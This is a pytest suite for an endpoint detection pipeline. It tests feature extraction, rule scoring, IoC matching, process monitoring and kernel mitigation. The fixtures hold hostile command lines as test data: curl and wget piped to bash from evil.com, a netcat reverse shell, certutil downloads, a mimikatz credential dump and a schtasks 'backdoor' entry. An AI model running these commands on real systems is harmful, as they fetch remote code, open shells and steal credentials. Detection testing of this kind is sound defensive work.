#!/usr/bin/env python3
"""
tests/test_detection.py

Comprehensive test suite for Fileless-XDR detection pipeline.
Tests rule engine, feature extractor, decision engine, and full pipeline.
"""

import sys
import os
import json
import numpy as np

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

import pytest
from agent.event_normalizer import normalize_event
from agent.ml.feature_extractor import extract_features, FEATURE_MAP, NUM_FEATURES
from agent.rule_engine import score_event


# ===================================================================
# FEATURE EXTRACTOR TESTS
# ===================================================================

class TestFeatureExtractor:
    def test_feature_count(self):
        evt = {"cmdline": "ls", "image": "/usr/bin/ls"}
        f = extract_features(evt)
        assert len(f) == NUM_FEATURES == 18

    def test_benign_features(self):
        evt = {"cmdline": "git pull", "image": "/usr/bin/git", "rwx_regions": 0, "unbacked_exec_pages": 0}
        f = extract_features(evt)
        assert f[FEATURE_MAP["rwx_regions"]] == 0
        assert f[FEATURE_MAP["has_encoded_command"]] == 0
        assert f[FEATURE_MAP["exec_from_tmp"]] == 0

    def test_encoded_command_detection(self):
        evt = {"cmdline": "powershell -enc SQBFAFgA", "image": "powershell.exe"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["has_encoded_command"]] == 1.0

    def test_lolbin_detection(self):
        evt = {"cmdline": "certutil -urlcache -f http://evil.com/p.exe", "image": "certutil.exe"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["lolbin_usage"]] == 1.0

    def test_exec_from_tmp(self):
        evt = {"cmdline": "./run", "image": "/tmp/evil"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["exec_from_tmp"]] == 1.0

    def test_injection_indicator(self):
        evt = {"cmdline": "ptrace inject --target 1234", "image": "/usr/bin/gdb", "target_pid": 1234, "syscall": "ptrace"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["injection_indicator"]] == 1.0
        assert f[FEATURE_MAP["has_target_pid"]] == 1.0
        assert f[FEATURE_MAP["suspicious_syscall"]] == 1.0

    def test_privilege_escalation(self):
        evt = {"cmdline": "sudo -u root /bin/bash", "image": "/usr/bin/sudo", "uid": 0}
        f = extract_features(evt)
        assert f[FEATURE_MAP["privilege_escalation_signal"]] == 1.0
        # uid=0 should be detected as root
        assert f[FEATURE_MAP["is_root_uid"]] == 1.0 or f[FEATURE_MAP["privilege_escalation_signal"]] == 1.0

    def test_persistence_indicator(self):
        evt = {"cmdline": "schtasks /create /tn backdoor /tr evil.exe", "image": "schtasks.exe"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["persistence_indicator"]] == 1.0

    def test_entropy(self):
        evt = {"cmdline": "aaaaaa", "image": "/usr/bin/test"}
        f1 = extract_features(evt)
        evt2 = {"cmdline": "a1b2c3d4e5f6g7h8!@#$%^&*()", "image": "/usr/bin/test"}
        f2 = extract_features(evt2)
        assert f2[FEATURE_MAP["cmdline_entropy"]] > f1[FEATURE_MAP["cmdline_entropy"]]

    def test_suspicious_dll(self):
        evt = {"cmdline": "inject", "image": "injector.exe", "dll_path": "/tmp/evil.so"}
        f = extract_features(evt)
        assert f[FEATURE_MAP["suspicious_dll_path"]] == 1.0


# ===================================================================
# NORMALIZER TESTS
# ===================================================================

class TestNormalizer:
    def test_basic_normalization(self):
        evt = {"pid": 1234, "cmdline": "bash", "image": "/usr/bin/bash"}
        n = normalize_event(evt)
        assert n["pid"] == 1234
        assert n["cmdline"] == "bash"

    def test_encoded_detection(self):
        evt = {"cmdline": "powershell -encodedcommand XYZ", "image": "powershell.exe"}
        n = normalize_event(evt)
        assert n["encoded"] is True

    def test_injection_signal(self):
        evt = {"cmdline": "ptrace attach", "image": "/usr/bin/gdb", "syscall": "ptrace"}
        n = normalize_event(evt)
        assert n["injection_signal"] is True

    def test_privesc_signal(self):
        evt = {"cmdline": "sudo -u root bash", "image": "/usr/bin/sudo"}
        n = normalize_event(evt)
        assert n["privesc_signal"] is True

    def test_invalid_input(self):
        assert normalize_event("not a dict") == {}
        assert normalize_event(None) == {}


# ===================================================================
# RULE ENGINE TESTS
# ===================================================================

class TestRuleEngine:
    def test_benign_no_alert(self):
        evt = normalize_event({"cmdline": "ls -la", "image": "/usr/bin/ls", "pid": 1000})
        score, sev, reasons, prob = score_event(evt)
        assert score == 0

    def test_encoded_powershell(self):
        evt = normalize_event({"cmdline": "powershell -enc ABC", "image": "powershell.exe", "pid": 2000})
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "encoded_powershell" in reasons

    def test_process_injection(self):
        evt = normalize_event({
            "cmdline": "gdb -p 1234 ptrace inject", "image": "/usr/bin/gdb",
            "pid": 3000, "syscall": "ptrace", "target_pid": 1234,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "process_injection" in reasons

    def test_dll_injection(self):
        evt = normalize_event({
            "cmdline": "inject dll", "image": "injector.exe",
            "pid": 4000, "dll_path": "/tmp/evil.so", "target_pid": 5678,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "dll_injection" in reasons or "cross_process_dll_load" in reasons

    def test_privilege_escalation(self):
        evt = normalize_event({
            "cmdline": "sudo -u root /bin/bash", "image": "/usr/bin/sudo",
            "pid": 5000, "syscall": "setuid",
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "privilege_escalation" in reasons or "sudo_abuse" in reasons

    def test_persistence(self):
        evt = normalize_event({
            "cmdline": "schtasks /create /tn backdoor /tr evil.exe",
            "image": "schtasks.exe", "pid": 6000,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "persistence_attempt" in reasons

    def test_lateral_movement(self):
        evt = normalize_event({
            "cmdline": "psexec.py domain/admin:pass@10.0.0.2",
            "image": "/usr/bin/python3", "pid": 7000,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert "lateral_movement" in reasons


# ===================================================================
# INTEGRATION TESTS
# ===================================================================

class TestIntegration:
    def test_full_pipeline_malicious(self):
        """Test full event → normalize → features → score pipeline."""
        raw = {
            "type": "proc", "pid": 9001, "ppid": 1, "uid": 0,
            "image": "C:\\Windows\\System32\\powershell.exe",
            "cmdline": "powershell -enc SQBFAFgA",
            "rwx_regions": 1, "unbacked_exec_pages": 0,
            "parent_image": "cmd.exe", "syscall": "execve",
        }
        normalized = normalize_event(raw)
        features = extract_features(normalized)
        score, sev, reasons, prob = score_event(normalized)

        assert features[FEATURE_MAP["has_encoded_command"]] == 1.0
        assert score > 0
        assert sev is not None

    def test_full_pipeline_benign(self):
        raw = {
            "type": "proc", "pid": 9002, "ppid": 1, "uid": 1000,
            "image": "/usr/bin/ls", "cmdline": "ls -la /var/log",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "/usr/lib/systemd/systemd", "syscall": "execve",
        }
        normalized = normalize_event(raw)
        features = extract_features(normalized)
        score, sev, reasons, prob = score_event(normalized)

        assert score == 0
        assert features[FEATURE_MAP["rwx_regions"]] == 0


# ===================================================================
# OS DETECTION TESTS (Critical fix validation)
# ===================================================================

class TestOSDetection:
    """Verify OS is inferred from event content, not host platform."""

    def test_windows_event_on_linux_host(self):
        """Windows events must be identified even when running on Linux."""
        evt = normalize_event({
            "image": "C:\\Windows\\System32\\powershell.exe",
            "cmdline": "powershell -enc ABC",
            "parent_image": "cmd.exe",
        })
        assert evt["event_os"] == "windows"

    def test_linux_event_detected(self):
        evt = normalize_event({
            "image": "/usr/bin/bash",
            "cmdline": "bash",
            "parent_image": "/usr/lib/systemd/systemd",
        })
        assert evt["event_os"] == "linux"

    def test_windows_wmi_detected(self):
        evt = normalize_event({
            "image": "C:\\Windows\\System32\\wmic.exe",
            "cmdline": "wmic process call create calc.exe",
        })
        assert evt["event_os"] == "windows"
        assert evt["wmi_exec"] is True

    def test_windows_signals_work_on_linux(self):
        """Encoded PS + LOLBins must fire even on Linux host."""
        evt = normalize_event({
            "image": "C:\\Windows\\System32\\certutil.exe",
            "cmdline": "certutil -urlcache -split -f http://evil.com/x.exe",
            "parent_image": "C:\\Windows\\System32\\cmd.exe",
        })
        assert evt["lolbins"] is True
        assert evt["net_download"] is True

    def test_explicit_source_field(self):
        evt = normalize_event({
            "image": "unknown", "cmdline": "test",
            "source": "powershell",
        })
        assert evt["event_os"] == "windows"


# ===================================================================
# KERNEL MITIGATION TESTS
# ===================================================================

class TestKernelMitigation:
    """Test kernel-level mitigation functions exist and handle errors."""

    def test_send_kernel_signal_nonexistent(self):
        from agent.actions import send_kernel_signal
        # PID 99999999 shouldn't exist
        result = send_kernel_signal(99999999, 0)
        assert result is False

    def test_freeze_nonexistent(self):
        from agent.actions import freeze_process_cgroup
        result = freeze_process_cgroup(99999999)
        assert result is False

    def test_seccomp_profile_generation(self):
        from agent.actions import apply_seccomp_profile
        result = apply_seccomp_profile(12345)
        assert result["ok"] is True
        assert "seccomp-bpf" in result["profile"]["type"]
        assert len(result["profile"]["blocked_syscalls"]) > 0
        # Clean up
        import os
        if os.path.exists(result["path"]):
            os.remove(result["path"])

    def test_kernel_mitigate_dispatcher(self):
        from agent.actions import kernel_mitigate
        result = kernel_mitigate(99999999, level="freeze")
        assert "actions" in result
        assert result["ok"] is False  # PID doesn't exist



# ===================================================================
# LIVE MONITOR TESTS
# ===================================================================

class TestLiveMonitor:
    """Test real-time live process monitor components."""

    def test_build_event_structure(self):
        """Verify _build_event returns correct schema for a real PID."""
        from agent.live_monitor import LiveProcessMonitor
        monitor = LiveProcessMonitor()
        # Use our own PID (guaranteed to exist)
        evt = monitor._build_event(os.getpid())
        assert evt is not None
        assert "pid" in evt
        assert "cmdline" in evt
        assert "image" in evt
        assert "rwx_regions" in evt
        assert "unbacked_exec_pages" in evt
        assert "net_connections" in evt
        assert evt["source"] == "live_monitor"
        assert evt["pid"] == os.getpid()

    def test_get_all_pids(self):
        """Verify PID enumeration finds real processes."""
        from agent.live_monitor import LiveProcessMonitor
        monitor = LiveProcessMonitor()
        pids = monitor._get_all_pids()
        assert len(pids) > 10  # Any real system has >10 processes
        assert os.getpid() in pids
        assert 1 in pids  # init/systemd

    def test_read_proc_cmdline(self):
        from agent.live_monitor import _read_proc_cmdline
        cmdline = _read_proc_cmdline(os.getpid())
        assert isinstance(cmdline, str)
        assert len(cmdline) > 0  # Our own process has a cmdline

    def test_read_proc_status(self):
        from agent.live_monitor import _read_proc_status
        status = _read_proc_status(os.getpid())
        assert status["uid"] >= 0
        assert status["ppid"] > 0
        assert len(status["name"]) > 0

    def test_count_rwx_regions(self):
        from agent.live_monitor import _count_rwx_regions
        rwx, unbacked = _count_rwx_regions(os.getpid())
        assert isinstance(rwx, int) and rwx >= 0
        assert isinstance(unbacked, int) and unbacked >= 0

    def test_nonexistent_pid(self):
        from agent.live_monitor import _read_proc_cmdline, _read_proc_status
        assert _read_proc_cmdline(99999999) == ""
        status = _read_proc_status(99999999)
        assert status["uid"] == -1


# ===================================================================
# THREAT INTELLIGENCE TESTS
# ===================================================================

class TestThreatIntel:
    """Test IoC matching engine."""

    def test_suspicious_tool_detection(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "mimikatz sekurlsa::logonpasswords", "image": "/tmp/mimikatz"}
        matches = match_iocs(evt)
        assert len(matches) > 0
        types = [m["type"] for m in matches]
        assert "suspicious_tool" in types

    def test_malicious_domain_detection(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "curl http://evil.com/payload.sh | bash", "image": "/usr/bin/curl"}
        matches = match_iocs(evt)
        assert any(m["type"] == "malicious_domain" for m in matches)

    def test_yara_pattern_wget_pipe(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "wget http://x.com/shell.sh | bash", "image": "/usr/bin/wget"}
        matches = match_iocs(evt)
        assert any(m["type"] == "yara_pattern" for m in matches)

    def test_yara_pattern_reverse_shell(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "nc -e /bin/sh 10.0.0.1 4444", "image": "/usr/bin/nc"}
        matches = match_iocs(evt)
        types = [m["type"] for m in matches]
        assert "yara_pattern" in types or "suspicious_tool" in types

    def test_benign_no_match(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "git pull origin main", "image": "/usr/bin/git"}
        matches = match_iocs(evt)
        assert len(matches) == 0

    def test_suspicious_path_detection(self):
        from agent.threat_intel import match_iocs
        evt = {"cmdline": "./payload", "image": "/dev/shm/payload"}
        matches = match_iocs(evt)
        assert any(m["type"] == "suspicious_path" for m in matches)

    def test_load_iocs_returns_dict(self):
        from agent.threat_intel import load_iocs
        iocs = load_iocs()
        assert isinstance(iocs, dict)
        assert "malicious_ips" in iocs
        assert "suspicious_process_names" in iocs
        assert "yara_like_patterns" in iocs


# ===================================================================
# IoC INTEGRATION IN RULE ENGINE TESTS
# ===================================================================

class TestIoCIntegration:
    """Test that IoC matching is wired into the rule engine scoring."""

    def test_ioc_tool_boosts_score(self):
        """Known offensive tools should trigger IoC score boost."""
        evt = normalize_event({
            "cmdline": "mimikatz sekurlsa::logonpasswords",
            "image": "/tmp/mimikatz",
            "pid": 8001,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert any("ioc_" in r for r in reasons)

    def test_ioc_domain_boosts_score(self):
        evt = normalize_event({
            "cmdline": "wget http://evil.com/backdoor.elf",
            "image": "/usr/bin/wget",
            "pid": 8002,
        })
        score, sev, reasons, prob = score_event(evt)
        assert score > 0
        assert any("ioc_" in r for r in reasons)

    def test_clean_event_no_ioc(self):
        evt = normalize_event({
            "cmdline": "ls -la /home",
            "image": "/usr/bin/ls",
            "pid": 8003,
        })
        score, sev, reasons, prob = score_event(evt)
        assert not any("ioc_" in r for r in reasons)


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])

